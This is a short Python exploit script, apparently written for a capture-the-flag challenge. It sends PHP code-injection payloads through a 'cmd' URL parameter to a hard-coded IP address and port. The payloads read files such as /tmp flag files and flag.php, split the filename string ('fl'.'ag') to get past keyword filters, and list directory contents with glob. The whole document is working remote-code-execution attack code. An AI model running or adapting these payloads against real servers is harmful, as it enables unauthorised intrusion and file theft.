import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(v, label=""):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        r=urllib.request.urlopen(url, timeout=25); b=r.read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return b""
    out=b.split(b"?>")[-1]
    print(f"[{label}] sent={v!r}")
    print("   OUT> " + out[:600].decode('utf-8','replace').replace("\n"," | ")[:600])
    return out

run("print(file_get_contents(glob('/tmp/*')[0]))?>x", "/tmp/flag via glob[0]")
run("print(file_get_contents(glob('/tmp/*')[1]))?>x", "/tmp/flag via glob[1]")
run("print(file_get_contents('/tmp/fl'.'ag'))?>x", "concat string")
run("print(file_get_contents('fl'.'ag.php'))?>x", "flag.php via concat")
run("print(implode(',',glob('[a-z]*')))?>x", "glob letters")
